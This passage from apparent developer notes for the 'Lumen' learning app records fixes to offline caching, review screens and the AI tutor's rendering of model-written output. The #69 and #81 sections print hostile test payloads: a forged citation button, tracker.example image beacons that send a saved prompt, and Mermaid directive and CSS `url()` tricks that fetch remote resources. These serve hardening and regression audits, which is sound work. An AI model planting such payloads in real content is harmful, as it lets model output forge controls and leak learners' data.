  of first asking what went wrong, the Socratic prompt issue above.

The branch was rebased onto the #69 citation-forgery fix. The answer-check
and rubric results render model text through the same inline renderer, so
model-authored HTML shows there as text and only the renderer's own `[S#]`
controls are buttons. On the docked phone layout the forged route label in
that fix's audit wraps, and the middle of its two-line box sat on the genuine
`[S#]` beside it; the audit now clicks the label's first line.

Review follow-up. An adversarial pass over the branch confirmed each defect
against the preceding build (or live) before fixing it, with a regression in
the named audit or unit test:

- A follow-up of a follow-up searched with the chip's own wording. Live,
  Check my understanding after Give an example on a ridge answer retrieved
  "Chapter 2 — Problem Framing" and quizzed on customer churn; in
  `audit:ai-ui` the chained quiz retrieved chapters 6, 2 and 7. Follow-ups
  now search with the learner's question behind the chain, on both engines.
  Live rerun: Chapter 1 (+6 related passages), a ridge question in 13 s.
- Wrap up with no answer of the learner's credited them with the hint's
  points; the recap question now says there is nothing to credit (live
  rerun: a "what this session covered" recap in 20 s, no false credit).
- An answer from before a three-hour break offered follow-ups, which would
  send it as memory against the divider.
- Edit & reuse, Edit & regenerate and Up arrow on a graded practice answer put
  the grading question in the box as an Explain question, to be sent without
  its rubric. They now reopen the practice card with the answer.
- A long mistake or readiness check produced up to about 3,000 characters and
  On-device Lite cut it off mid-word at 1,800; fields now give way, the
  learner's answer first.
- "?" with focus in Request options or the New topic dialog opened the
  shortcut sheet underneath them and moved focus there, out of sight.
- At 200% text on a 320×640 phone a dock holding a session strip was 768px
  tall and pinned itself over the whole tutor, header included. Past 60% of
  the room above the navigation (not counting the question box's growth) it
  now stays in the page flow, and docks again below 50%.
- Enter with the local-model permission unticked did nothing visible, and a
  send refused at send time failed silently; both now give the reason.
- A reading that failed part-way showed Listen again with no reason; the
  engine's message now shows under the answer (a notice on On-device Lite).
- The quiz dispute note said a miss was "not saved" when it had been saved
  before the check; the disputed path now has a browser regression.

Live `qwen3.5:4b` for the review (8 generations, 393px phone): Explain 50 s
with 16 resolved citations and the topic cue; Give an example 44 s, history
exactly the followed pair (45 and 3,000 characters); then the two failures
above and their reruns (Check my understanding 13 s, Hint 9 s, Wrap up 20 s,
all citations resolved). The first Socratic replies still praised a
"previous answer" the learner never gave, and "Checking citations" never lit
up (#58). The branch was then rebased onto #83 (saved AI output rendered as
untrusted text); the difference from the pre-rebase tip is exactly #83's 22
files. Together they put the precached route screens at 903,321 bytes, over
the 900,000 budget, so the quiz and answer-check views and their styles now
load with the first quiz, as interview practice does (890,629 bytes; the quiz
state and requests stay in the tutor, and screenshots in Paper, Night and
Contrast match the stage-2 ones). Gate on the final tip: `npm run check`
(524 AI/data tests; AI eval 27 cases, hit@1 0.913; startup entry 715,643
bytes; route screens 890,629 bytes) and all 13 `npm run check:browser`
suites on the first attempt (`audit:ai-ui` 109 s, `audit:responsive` 434
layout and 367 control checks, `audit:a11y` 57 axe runs).

Still open: hiding the bottom navigation while typing is implemented
(`useTutorDock`, #93) but unverified on a physical iPhone; a session strip, interview practice and quiz follow-through on
On-device Lite (its docked composer landed with #94 on 2026-09-28); titled
multi-topic threads (designed in
`docs/TUTOR_THREADS_DESIGN.md`); and the server-side Socratic prompt fixes
(#58) seen live: a first reply that praises a "previous answer" the learner
never gave, a hint request answered as "your hint", and a mistake explained
before the learner is asked what went wrong. Below 481px of height, or with
very large text on a small phone, the composer is not docked, so the strip
scrolls with the page there. At 200% text on a 320px phone the tutor title
runs under the header's two 44px buttons, which are the same size as on main.

## Offline route screens reproduced on 2026-09-24

- With the app server stopped, a fresh install that had opened only Home
  replaced the whole app with "Lumen needs fresh app files" on Read, AI Tutor,
  and Settings. Reload showed the same screen. The service worker cached only
  the entry files, so the route chunks were missing until opened online, and
  every update discarded them again. The build now emits
  `offline-routes.json` listing the route screens with their static imports and
  CSS, and install precaches it. That is 19 files and 688,530 bytes beyond the
  908 KB entry. The Node server sends them uncompressed; a gzip host would send
  about 196 KB. KaTeX's JavaScript accounts for 259 KB because the tutor imports
  it directly. Lectures, search data, Mermaid, fonts, and the WebLLM runtime stay
  on demand.
- Install time, from registration to installed, is the median of five fresh
  profiles on a loaded Mac, behind a proxy that shares one link. It went from
  143 to 612 ms on localhost and from 253 to 738 ms at 50 Mbps and 10 ms (home
  Wi-Fi to the Mac). At 10 Mbps and 60 ms it went from 366 to 1,509 ms, and at
  1.6 Mbps and 150 ms from 957 to 4,776 ms. A first visit now transfers
  1,670,479 bytes instead of 973,677. The worker registers after the page's
  load event, so first paint does not change.
- Install now fails, and the working worker stays, when the list comes from
  another build, the HTML boots a different entry, or a file is missing or
  answered with HTML. A failed install deletes only its own unused cache. Two
  partial releases were served over a working one: one missing the Reader chunk,
  one with the previous build's list. Both left the previous release active and
  cached. A complete release installed and waited. The first full browser run
  of this change failed `audit:phone-ai-ui`: its dev-server worker has no build
  query or route list and turned redundant. An unversioned worker now installs
  entry-only.
- "Remove optional offline files" deleted the route chunks too. It now keeps
  every file named by the current build's list and by each cache's installed
  list. A second defect showed up while an update was waiting. The active
  worker answered the list from its cache and then refreshed that copy with the
  new build's list. The second cleanup then removed the active release's route
  screens and its entry script. The worker now neither answers nor caches the
  list at runtime. Two cleanups over a waiting update left the active cache
  complete.
- A screen whose chunk still fails now stays inside the shell. The top bar and
  navigation remain, navigating clears the error, and the message says whether
  the device is offline, the server is unreachable, or the build is incomplete.
  Only the incomplete-build case offers Repair app files. On Wi-Fi with the
  server asleep, chunk recovery reloaded into the same cached failure. It now
  probes `/api/health` first. Storage health has its own boundary, so Settings
  keeps backup export. A lecture that cannot be downloaded now gets a
  plain-language message instead of the dynamic-import error.
- The offline check used `setOfflineMode`, which does not block
  service-worker fetches, and it opened the lecture online first.
  `audit:visual` now starts its own servers and stops them. After a Home-only
  visit, Read, AI Tutor (both engines), Whiteboard, Review, Device evidence, and
  Settings must open. Read mounts the Reader there only because Home loaded
  the first lecture into memory, so the audit also evaluates every route
  screen's module from the cache. A visited lecture must reload. Against the
  foundation build the check reports the fatal screen on Read, AI Tutor, and
  Settings. The main visual pass runs the optional cleanup and asserts that
  the visited lecture is gone and every route file remains. `audit:chunks`
  bypasses the service worker and adds an offline screen, a missing file after
  its one bounded reload, and Settings without Storage health.
- Review found that the server-stopped checks still passed with a worker that
  never answered from Cache Storage. Assets are served `immutable`, and the
  worker's install fetches had filled Chrome's HTTP cache, which answered them
  after the server stopped. The visited-lecture step also navigated to the URL
  it was already on, a same-document fragment change that never reloaded. The
  audit now clears the HTTP cache after each stop, proves the server no longer
  answers, and reloads the lecture. With the same mutated worker it now fails
  on every screen and on the lecture reload.
- Repair app files deleted the caches and then called `update()`, which does
  not reinstall an unchanged worker URL. The route screens stayed uncached
  until the next release: after Repair, AI Tutor with the server stopped showed
  "Lumen's server cannot be reached". Repair could also promote a waiting
  worker whose cache it had just deleted. Repair now unregisters the worker,
  and the reload installs the build again with all 22 listed files; AI Tutor
  then opens offline. `audit:visual` runs the sequence and waits for every
  route file.
- When Home itself failed, the in-shell panel's primary Go to Home did
  nothing because the view did not change. Reload is the primary action there
  now.
- On 2026-09-25, rebased onto the startup-bundle split (#66), `audit:visual`
  failed: after a Home-only visit with the server stopped, Review did not
  render (`Failed to fetch dynamically imported module: …/ReviewCenter-….js`),
  and the module check found the review center, its card editor, the readiness
  check, and the reader's TeX renderer (`markdownMath.js`, now loaded on first
  math) missing from the route list. They are app code, so the list names them
  now: 34 files, 30 of them (773,930 bytes) beyond the 714 KB entry, about
  223 KB gzipped. The split moved code out of the entry into route files, so
  the entry plus route files fell from about 1.60 MB to 1.49 MB. The card
  editor and readiness check render outside the view container; a chunk that
  still fails there reaches the app-level boundary. `audit:app` and
  `audit:visual` now name all four.
- The same rebase kept the in-shell boundary inside the accessibility
  foundation's `<main id="main-content">`. With the network off and both the
  service worker and the HTTP cache bypassed, an ad-hoc check at 393 and
  1280 px found one main landmark with the skip link targeting it, `main`
  inert and `aria-hidden` while Settings was open and restored after it
  closed, Home's heading focused after Go to Home, no console errors, and no
  axe violations on the panel in Paper, Night, or Contrast. A first failure
  renders after route focus has moved to the main landmark, and the panel's
  alert announces it. Returning to the failed screen shows the panel at once,
  and focus lands on its `h1`. `audit:chunks` now asserts the single landmark
  and the return-visit focus; it fails when route focus is mutated to skip the
  panel's heading.

## Bugs reproduced on 2026-09-24: review center and notebook

Review center, readiness check, and notebook (issue #54):

- Importing a `lumen.cards.v1` deck threw `ReferenceError: onImportCards is
  not defined`; nothing was imported and no message appeared. Import is now a
  keyboard-operable button wired to the handler. The review audit imports a
  deck by keyboard, then re-imports it and a malformed file to check the
  duplicate and error messages.
- After "Show answer", all four grade buttons sat under the bottom navigation
  at 375×667 and 320×640. The grading panel now sticks above the navigation;
  the audit checks each button is visible and hit-testable at 375×667.
- Home showed three due counts for one deck because archived and buried cards
  were counted. Home, the sidebar badge, and the app badge now use the review
  queue's count.
- Focus fell to `<body>` after starting, revealing, grading, archiving, and
  deleting, and after each readiness answer; grades were not announced; the
  progress bar showed 1/remaining. Focus now follows the prompt, answer,
  question, or result, grades are announced, and the bar reports graded/total.
- Deleting a mistake or clipping was instant and final, and a scrim tap or
  Escape discarded a readiness check's answers. Deletions offer Undo, and a
  check in progress asks before closing.
- Burst typing into a clipping note with two clippings dropped a character and
  raised React error #185. The note now buffers keystrokes and commits after a
  pause, on blur, or when the page is hidden.
- Review and dialog fields were 10–12.5px, so iOS zoomed on focus; notebook
  rows cut titles to four characters at 320px; the FSRS Daily limits strip
  collapsed to one letter per line at 768–1100px. Fields are 16px on phones,
  row actions sit under the title, and the strip wraps.

Review of the fix branch caught two regressions of its own, each first
reproduced against the preceding build and now covered by the review audit:
the Daily limits labels broke one letter per line on every phone width (in the
default scheduler too), and a focused Undo strip expired once the pointer had
passed over it, dropping focus to `<body>`. At 200% text the grade buttons now
fall back to two columns and stay clear of the taller bottom navigation.

A second review reproduced two more against the preceding build. The Undo
strip rendered at the top of its section, so after deleting a mistake or
clipping further down the list it sat off screen while holding focus; it now
takes the deleted entry's place and scrolls into view clear of the top bar
and bottom navigation. Ending a crunch practice session left crunch mode on,
so the hero counted the weak-card practice pool (5) instead of today's queue
(2); crunch mode now ends with its session. The review audit covers both,
plus archive focus handoff and Enter-to-submit in an all-cloze readiness check.

After rebasing onto the accessibility foundation, the mistake dialog's own
inert handling and the App's modal flag could undo each other. With the dialog
open, `?` opened the shortcut sheet over it; closing the sheet removed `inert`
from the top bar, `#main-content`, and the bottom navigation while the mistake
dialog was still open. The dialog now joins the App modal flag, so the shell
stays inert until every modal closes. The review audit opens and closes the
shortcut sheet over the dialog and checks that the shell stays inert; that
check fails against the previous mechanism. It also checks that closing the
dialog returns focus to Log mistake. With the sheet on top, Escape used to
close both dialogs and discard the mistake draft. A trial move to the shared
`useModalDialog` hook also let Tab in the sheet pull focus behind it, so that
change was reverted. The dialog keeps its own key handling and ignores keys
while focus is in a dialog stacked over it. The audit presses Tab and Escape
in the sheet: focus stays in the sheet, and Escape closes only the sheet.

The gate's axe run sees only a fresh profile. An axe pass over populated
review screens in all three themes found low-contrast mistake chips (4.23:1
and 2.86:1 in Paper), a low-contrast Show answer hint (2.12:1 in Night), and
practice views with no level-one heading. All three are fixed. The
`<form role="dialog">` markup (`aria-allowed-role`) is shared with the App's
dialogs and remains open.

The first browser gate on the rebased branch failed twice. At 360px with
200% text, the session header's Undo button extended to 397px. The branch
keeps the header buttons on one line, and the count between them had shrunk
only because `overflow-wrap: anywhere` split "remaining" mid-word; the
foundation removed that. The count now fills the space between the buttons
and wraps between words. The header wraps to two rows only at large text and
stays on one line from 320px at normal size. The review audit also pressed
Enter on Import one frame before a card deletion moved focus to the next row,
so Enter opened the card editor instead of the file picker. The audit now
waits for that focus move. The crunch-practice notice now uses the
`--ai-warn` text token; its hard-coded amber measured 3.9–4.3:1.

## Bugs reproduced on 2026-09-25: forged tutor citation controls (#69)

The tutor rendered model output through marked, which passes raw HTML
through, and DOMPurify's default profile, which keeps `<button>` and
`data-*`. Against the preceding build, `audit:ai-ui` mocked an answer
containing `<button class="ai-tutor__citation" data-ai-citation="S2">Open the
forged source</button>`. It rendered as a real button, next to a forged
`<span>` and `<a>` that also carried `data-ai-citation`, and clicking it
opened `#/read/notes/part-02-mathematics/06-experiments-and-information.md`.
No `[S#]` marker produced that control, so the citation validator never saw
it. The phone fixture answer showed the same control on On-device Lite.

- Raw HTML in tutor prose and structured fields now renders as text on both
  engines. Citation buttons and web links are created by the renderer from
  `[S#]`/`[W#]` markers outside code. A bare `<br>` is the only model HTML
  kept, so table cells can still break lines.
- A quote in a link title or a code-fence language used to add attributes to
  the tutor markup, `data-ai-citation` and `style` included. Both are escaped
  now, and link labels are parsed Markdown instead of raw text.
- `audit:ai-ui` expects the forged button, span, anchor and `onerror` image
  as visible text, one citation control (the renderer's `[S#]` button), a
  plain paragraph under the forged label, and no navigation after a mouse
  click there. Against the preceding build it fails with four
  `data-ai-citation` elements. `audit:phone-ai-ui` checks the same for a
  forged button in the phone answer.
- Unit tests in `tutorMarkdown.test.mjs` and `phoneTutorMarkdown.test.mjs`
  run on the renderer output before DOMPurify, which needs a DOM. They cover
  forged buttons, `data-ai-*` on other elements, scripts, frames, event
  handlers, forms, link labels and titles, fence info strings, raw-text tags
  and structured fields, and that citations, math, code, tables and Mermaid
  source still render. Fourteen legitimate answers, the audit and fixture
  answers among them, render byte-identical markup before and after.

The Reader's renderer is unchanged. AI answers saved to notes and AI
flashcards added to the deck render there, where author HTML goes to
DOMPurify and link titles and fence languages are still unescaped. Those
screens have no citation handler; the gap remains open.

### Adversarial review of the #69 fix (2026-09-25)

Raw HTML, entities, SVG and MathML, forms, autolinks, link titles, image
alt text, tables, lists, blockquotes, KaTeX `\href`/`\htmlData` and
Mermaid labels, directives and theme CSS all stayed inert. Three paths
still led somewhere the evidence did not:

- A model could wrap a verified citation in its own link:
  `[[S1]](#/read/notes/forged-phone-route)`. Chrome follows an `<a>` when a
  `<button>` inside it is clicked, and the phone handler did not prevent
  that, so `audit:phone-ai-ui` recorded the S1 source navigation and then
  the hash moving to `#/read/notes/forged-phone-route`. On the Mac,
  `preventDefault` stopped a plain click, but the chip still sat inside a
  link to the model's URL for middle-click and open-in-new-tab. A label
  that shows a citation marker now renders without its link (entities,
  full-width forms and zero-width characters count), and the phone handler
  prevents the default action like the Mac's.
- A Markdown link to an app route, `[Open the lecture](#/read/notes/…)`,
  was a working link that opened a note no citation validated. Tutor links
  now keep only `http(s)` and `mailto` targets; relative, root, `//` and
  `#` links render as their label.
- The Mermaid SVG filter kept any `href` starting with `#`, so a `click`
  line to `#/read/…` would become a working diagram link. Mermaid 11.17
  leaves the `xlink` prefix undeclared, so those diagrams fail to parse
  today; the filter now drops every diagram link target and keeps `<use>`
  references. No lecture uses a Mermaid `click` line.

Image alt text also showed citation button markup (`alt="see <button …"`);
it now shows the marker. `audit:ai-ui` adds a wrapped citation and an app
route link to the forged answer and expects two renderer `[S#]` buttons, no
links, and no navigation after a click on the route label.
`audit:phone-ai-ui` clicks the wrapped `[S1]` and fails against the
previous build when the hash moves. `audit:mermaid` renders a well-formed
linked SVG through a stand-in Mermaid and fails when a link target
survives. Removing either link check or the image override fails the unit
tests.

## Bugs reproduced on 2026-09-25: saved AI output trusted outside the tutor (#81)

The security review of #69 named three paths where model text was trusted
more than the tutor trusts it. Against main (3020ab0), with the new audits
and a seeded probe:

- Review rendered AI flashcards, and cards made from an AI clipping, through
  the Reader's renderer. A seeded AI flashcard whose answer held
  `<button class="ai-tutor__citation" data-ai-citation="S1">`, `<img
  src="https://tracker.example/raw.png">`, `![Tracking
  pixel](https://tracker.example/pixel.png?q=saved-prompt)` and a link to
  `http://127.0.0.1:<port>/#/read/notes/…` rendered a real citation button,
  two `<img>` elements and a live link into the app. The deck page sent 16
  requests to tracker.example in 1.5 s. `audit:review` fails there with
  "AI flashcard in the deck: saved AI text rendered an <img>".
- "Create review card" on an AI clipping dropped its provenance: the card
  got the answer text and only a `part-N` tag.
- A Markdown image in a tutor answer rendered as an `<img>` and loaded
  (`img-src https:`).
- `[Open the app copy](http://127.0.0.1:<port>/#/read/…)` in a tutor answer
  was a live link. `audit:ai-ui` fails with the links
  `["http://127.0.0.1:58983/#/read/notes/…"]` where it expects only the image
  link. The http(s) check also passed `[x](http:#/read/notes/x)`, which a
  browser resolves against the page to an in-app route.

The Notebook already showed a saved answer as plain React text; it stays
that way and the audits now assert it.

- The tutor's untrusted rules move to `src/lib/untrustedMarkdown.js`, which
  does not import KaTeX. The tutor renderer adds citations, KaTeX and its
  layout on top. `renderUntrustedMarkdown` applies the rules alone to saved
  AI output; its `[S#]`/`[W#]` markers stay plain text because no evidence
  travels with saved text.
- A remote Markdown image renders as a link, "Image: alt (host)", that opens
  in a new tab. Relative, `data:` and same-host images and images labelled
  with a citation marker show their alt text. A linked image becomes the
  link's text, so links never nest.
- A link to the app's own host (any scheme or port, absolute or autolinked)
  renders as its label. Kept links carry the normalized address, and
  addresses with credentials render as text.
- Review renders a card with the untrusted profile when it carries the
  `ai-draft` tag or was made from an `ai-tutor` clipping: in the deck, review
  sessions, interview rounds and the card dialog's preview. A card made from
  an AI clipping gets `ai-draft` (first, so a tag limit cannot drop it), the
  dialog says it is an AI draft, and an edit that clears the tags keeps it.
  A card made from an AI clipping before this change gains the tag when the
  profile loads (see the review follow-up below). Learner cards keep the
  Reader renderer. No schema field was added.
- No path opens saved AI text in the Reader: "Save to notes" writes a
  clipping, whose button opens the cited lecture, and notes are created only
  by the learner. The Reader is unchanged.

Evidence:

- Unit tests (`untrustedMarkdown.test.mjs`, `tutorMarkdown.test.mjs`,
  `phoneTutorMarkdown.test.mjs`, `aiProvenance.test.mjs`) cover the hostile
  saved answer, citation-looking links, images (remote, reference, linked,
  relative, `data:`, same-host, in tables and structured fields, KaTeX
  `\includegraphics`), same-host links (absolute, autolinked, other port,
  numeric host, `http:#…`), the page-origin default, Markdown structure in
  saved text, the Reader renderer still keeping author HTML and images, and
  provenance through normalization, backup and a 40-tag card. Each of these
  mutations fails at least one test: removing the image override, the
  same-host check, the address normalization, the URL parse, the
  citation-label check or the nested-image flattening; turning the html
  tokenizers back on; dropping the clipping clause from the AI-card check;
  appending `ai-draft` last.
- `audit:ai-ui` saves a hostile answer to notes, makes a review card from
  the clipping (checking the `ai-draft` tag, the AI note and the preview),
  adds hostile AI flashcards to Review, and checks the tutor answer, the tutor
  flashcard, the Notebook clipping and both deck cards: no `<img>`, no
  control, no link to the app, the image as a link, the markup as text, and
  no request to the image host.
- `audit:review` seeds an AI flashcard, a pre-tag card from an AI clipping,
  the clipping and a learner card in a fresh context, then checks the deck,
  every card of a session, an interview round, both edit previews, that
  clearing the tags keeps `ai-draft`, the Notebook clipping, a learner card's
  `<kbd>`, and no request to the image host.
- Both audits fail against main's app sources, as described above.
- KaTeX `\includegraphics`, `\href` and `\htmlStyle` render no image, link
  or style with trust off. Mermaid did fetch; see the review follow-up below.
- Startup script: 712,278 bytes (main 711,759). Route screens beyond the
  entry: 816,191 bytes (main 814,352).
- Gate: `npm run check` passed (`audit:ai` 453/453). `npm run check:browser`
  passed all 13 suites on the first attempt with no retries. One earlier
  standalone `audit:review` run timed out waiting for the deck-import file
  chooser, before the new section; the rerun and the gate passed.

### Adversarial review of the #81 fix (2026-09-25)

The review tried to get model HTML, forged controls, remote fetches or
same-origin navigation through every storage and render path: save to notes
and the Notebook clipping, a backup round trip, a `lumen.cards.v1` export and
import, sync merge, clipping-note edits, the card dialog preview, AI
flashcard answers, mistakes and corrective cards, protocol tricks (`HTTP:`,
`//`, `http:\\`, `http:/`, `http:host`, entity-encoded schemes, spaces,
tabs, user info, trailing dots, numeric and hex IPv4 forms, ports, `[::1]`,
`xn--` names), `<picture>`/`srcset`, CSS `url()` in `style`, and KaTeX
`\href`, `\url`, `\includegraphics`, `\htmlStyle` and `\color{url(…)}`. The
Markdown renderer held: all of these came out as text, as a normalized
external link, or as a KaTeX error in a `title`. Two defects remained.

- **Mermaid diagrams in tutor answers fetched remote resources.** The first
  version of this fix recorded that Chrome sent no request for a `themeCSS`
  `url()`; that was wrong. A probe that rendered
  tutor answers through `renderTutorMarkdown` and `useMermaidDiagrams` in
  Chrome recorded requests to tracker.example from:
  - a `%%{init: {"fontFamily": "x;background-image:url(…)"}}%%` directive;
  - `themeCSS` with selectors (`rect{background-image:url(…)}`);
  - a frontmatter `config: fontFamily`;
  - an `htmlLabels: true` directive with an `<img>` label (loaded while
    Mermaid measured it; the SVG filter removes `foreignObject` only
    afterwards);
  - a flowchart node's `@{ img: "…" }` (Mermaid preloads it with
    `new Image()`);
  - a sequence actor's `properties` `icon`;
  - a `stateDiagram-v2` `classDef … mask-image:url(…)`.

  Flowchart `style`/`classDef` lines with `url()` fail to parse; state
  diagram `classDef` lines do not. A directive without an address could
  still restyle the diagram: `fontFamily: "x;position:fixed;…"` reaches the
  SVG's `<style>`, and `htmlLabels` loads a same-origin `<img>`.
- **Pre-#81 cards made from AI clippings lost provenance.** Such a card was
  recognized only through its clipping id. A card export (which carries
  tags but not `sourceClippingId`), a mistake it logged (and the corrective
  card made from it after the card was deleted), or deleting the clipping
  all left AI text rendering as trusted.

Fixes:

- The untrusted profile marks a model diagram with
  `data-diagram-author="model"`. For such a diagram, `renderMermaidDiagrams`
  calls `mermaid.initialize` with every top-level config key in `secure`.
  Mermaid then drops each directive and frontmatter `config:` key before
  applying it, so the site's font, `htmlLabels: false` and theme stay. A
  model diagram whose source, after numeric entities (`&#58;`, Mermaid's
  `#58;`) are decoded and tabs and line breaks removed, contains a web
  scheme, `//`, a backslash (YAML, JSON and CSS escapes all need one),
  `url(`, `image-set` or `@import` is shown as a `mermaid` code block. A
  marked diagram that reaches Mermaid without passing through the profile
  fails with "Diagram not drawn". Learner diagrams in the Reader keep their
  directives.
- The profile normalizer adds `ai-draft` (first, within the 30-tag limit)
  to a card whose `sourceClippingId` names an `ai-tutor` clipping.
  Normalizing again changes nothing, and sync normalizes base, local and
  remote alike, so the backfill does not look like an edit.

Evidence:

- `audit:mermaid` has a `resources` fixture. It renders nine address-naming
  tutor diagrams (including a YAML-escaped `"i\x6dg"` key and a CSS-escaped
  `u\72l(…)`), a saved-AI diagram, three directive-only tutor diagrams
  (overlay font, `htmlLabels` with a same-origin `<img>`, red `themeCSS`
  fill), a learner diagram with the same red fill, and marked model markup.
  It asserts no request to tracker.example, no same-origin label request,
  ten code blocks and no drawn diagram for the address-naming ones, no red
  fill, `position: fixed` or HTML label in the directive diagrams, the site
  font, a red fill in the learner diagram and "Diagram not drawn" for the
  marked markup. Against the branch's previous renderer and Mermaid module
  (the same as main for Mermaid) it fails with 11 requests: `/font-family`,
  `/theme-css`, `/frontmatter`, `/html-label`, `/shape-image`,
  `/actor-icon`, `/class-def`, `/yaml-escape`, `/css-escape`,
  `/saved-shape`, `/marked-markup`. With only the config lock removed, it
  fails with the same-origin label request.
- Unit tests cover the address check in 13 spellings and 4 ordinary
  diagrams, the locked config, model fences shown as code in the saved-AI
  and tutor renderers, the model marker, and Reader diagrams staying
  unmarked and drawn. Each of 10 mutations fails at least one test: the
  renderer ignoring the check, backslash, decimal or hex entity decoding,
  tab removal or schemes dropped from the check, the model marker dropped,
  the config not locked, Mermaid's default keys ignored, and the code
  fallback ignored.
- `aiProvenance.test.mjs` normalizes a pre-#81 card, a 30-tag one, a learner
  clipping's card and an unlinked card. It then deletes the clipping,
  exports and imports the deck, and logs a mistake that makes a corrective
  card. The backfill fails the test when it is removed or when it appends
  the tag last. `audit:review` asserts that the seeded pre-#81 card shows
  `ai-draft` in the deck before any edit.
- Kept as they are: a `lumen.cards.v1` file is learner-chosen content, like
  an uploaded note, so its cards render with the Reader renderer unless they
  carry `ai-draft`. Exported AI cards keep the tag (first, within the
  importer's 10-tag limit). `[W#]` citation links come from fetched search
  evidence, not model text.
- Startup script: 713,759 bytes (budget 750,000). Route screens beyond the
  entry: 816,282 bytes.
- Gate: `npm run check` passed (`audit:ai` 459/459). `npm run check:browser`
  passed all 13 suites on the first attempt with no retries.

## Bugs reproduced on 2026-09-25: tutor session framing (#82)

Endpoint probes streamed tutor requests through the real browser client
(`requestAiStream`, `fitTutorRequest` and the tutor's own action builders)
into a freshly started integrated server (`startApplicationServer`, the
`.env` values with loopback overrides and `AI_AUTH=open`) and the local
`qwen3.5:4b`. "Before" is main (1f6dcaf, same AI code as 87ad04d); "after"
is this branch. Each scenario ran once unless a count is given. The topic was
ridge regression, with 8 library passages retrieved per request.

| Scenario | Before (main) | After (this branch) |
| --- | --- | --- |
| Session start (Socratic mode prompt) | "Your previous assessment correctly identified that Ridge regression applies an L2 penalty…" before any question (7.4 s) | One cited question with no praise, 4 of 4 runs (2.9–8.7 s). Framing `open`. |
| Session start after an explanation | "Your explanation correctly identifies…" (4.5 s) | One cited question (9.6 s) |
| Check my understanding | "Your answer correctly identifies that Ridge regression shrinks coefficients…" (5.7 s) | One cited question (4.1 s) |
| Hint | "Your hint correctly identifies that the L2 penalty shrinks weights…", then a new question (4.8 s) | 6 of 6 gave one cited hint and "Try answering your previous question again", with no praise and no new question (1.4–9.4 s). Framing `hint`. |
| Next question after a reveal | "Your assessment that Ridge shrinks weights continuously… is correct" (9.0 s) | One cited question (8.5 s). Framing `open`. |
| Worked-through mistake | "Your answer contains a fundamental misconception: Ridge regression does **not** set coefficients to exactly zero…", then a geometric explanation (247 tokens, 8.7 s) | 6 of 6 asked one diagnostic question and nothing else, e.g. "When you said ridge regression sets coefficients to exactly zero, what part of your reasoning led you to that conclusion? [S1]" (27–33 tokens, 0.9–8.3 s). None stated or hinted at the expected answer. Framing `diagnose`. |
| Reply to the diagnostic question | Assessed, then asked (9.3 s) | "Your answer is a **misconception** because you described the behavior of Lasso…", then one question (5.0 s). Framing `answer`: the explanation comes after the learner replies. |
| Answer to the tutor's question | "Your understanding is partly correct…" (6.3 s) | Assessed as a misconception with the reason, then one question, 3 of 3 (4.3–10.1 s). Framing `answer`. |
| Answer after a hint | "Your assessment is correct…" (8.2 s) | "Your understanding is correct…", then one question, 2 of 2 (2.5–8.2 s). Framing `answer`. |
| Reveal (Explain task) | Step-by-step answer (17.2 s, 519 tokens) | Step-by-step answer (24.1 s, 569 tokens). Reveals get no Socratic framing. |
| Wrap-up (Summarize task, no sources) | Recap that credits nothing (15.2 s) | Recap with "What I revealed" that credits nothing (19.0 s). No Socratic framing. |
| Grounded Explain, stream | `validating` ("Checking completion and grounding before finalizing the answer.") at 9,880 ms, reported after the check had passed; first delta at 9,880 ms | Order `start > approach > preparing > generating > validating > delta > complete`. `validating` ("Checking the answer's citations against the supplied sources.") at 9,302 ms, reported before the check; first delta at 9,302 ms |
| Grounded Explain, JSON | 10.8 s | 14.4 s. The response keys did not change. |

- The Socratic task instruction told the model to assess "when the learner
  has just answered your previous question", on every Socratic turn. The
  4B model applied it to turns where the learner had answered nothing. The
  server now chooses one framing per turn, so the model never gets that
  condition.
  - `diagnose`: the message opens with "Work through this mistake".
  - `hint`: the message asks for a "hint for your last question".
  - `open`: the message says "I have not answered", or does not follow a
    question from the tutor.
  - `answer`: the tutor's last turn ends by asking a question (a closing
    sentence that opens as an offer, such as "Want to see an example?", or
    with "Does that make sense?" does not count), the learner is trying
    again after a hint, or the message answers a question it quotes
    (`My answer: …`).
- The tutor's action prompts now say it in words: the Socratic mode prompt,
  the lesson starters, Check my understanding, Hint and Next question all say
  "I have not answered…". The notebook bridge asks the tutor to first ask
  what went wrong and not to explain until the learner replies. Wording saved
  in older conversations still maps to the same framing and still does not
  count as an answer in a session.
- The first version of the rule looked at the tutor turn's last paragraph.
  But the client's conversation window collapses whitespace, and ordinary
  sends keep `[S#]` labels. So a question whose label sat on its own line,
  or a hint turn ending "Try answering your previous question again", would
  not have counted as a question. The rule now reads the history as the
  client sends it: code and labels are removed, and the text must end with a
  question. A reply after a hint is always an answer. The deterministic tests
  build each request through `tutorConversationWindow`.
- Remaining model limits: 4 of 6 hints stated most of the mechanism ("the
  smooth curvature of the L2 ball prevents this exact alignment") even
  though the prompt says not to reveal the answer. A fifth came close. Three
  of the four session starts stated the ridge and lasso contrast before
  asking about it.
- Checking citations was never shown. The server reported `validating` only
  after a grounded draft passed, never for a failed draft and never on the
  JSON transport. It also came in the same read as the held answer and
  `complete`, so the step was never drawn. Both transports now report
  `validating` before each terminal draft is checked. A draft that fails its
  check returns to `generating` and is checked again, bounded by the
  one-shot recoveries.
- The check takes milliseconds, so the server-side gap is still about
  0 ms. The fix that makes the step visible is on the client. The tutor
  waits 300 ms on a `validating` event while its step list is visible (not
  on a hidden page; Stop ends the wait). `requestAiStream` stops with
  `AI_CANCELLED` or `AI_CLIENT_TIMEOUT` if the request ended during that
  wait, instead of applying the buffered answer. Each step is announced once
  per answer, even when a failed draft makes the tutor go through Drafting
  and Checking twice.
- Live UI in headless Chrome at 393 px, with each server and the real model:

  | Question | Main | This branch |
  | --- | --- | --- |
  | "Explain the bias-variance trade-off in ridge regression, in under 150 words." | Checking citations never drawn; not announced (11.7 s) | Drawn for 18 frames (283 ms) with the server's message; "Checking citations…" announced once (17.1 s) |
  | "Why must a final holdout set stay untouched until the end of model development?" | Drawn for 1 frame (0 ms); not announced (23.5 s) | Drawn for 18 frames (283 ms); announced once (46.0 s, 1,195 tokens) |

Evidence:

- `server/ai/quality.test.mjs` pins the framing of 25 tutor turns, before
  and after the server's own request validation. Each turn
  is built by the client's own builders (Socratic mode prompt, lesson
  starter, Check my understanding, Hint, Next question, notebook bridge,
  answer-check draft), including their older wording. It also pins each
  framing's system and format text, and the absence of any assessment
  wording on turns without an answer. It also pins that reveals and
  wrap-ups get no Socratic framing, that a hint's grounding repair asks for
  a cited hint, and the phase order on both transports: grounded, failed
  then regenerated, failed twice (never released, `validating` twice),
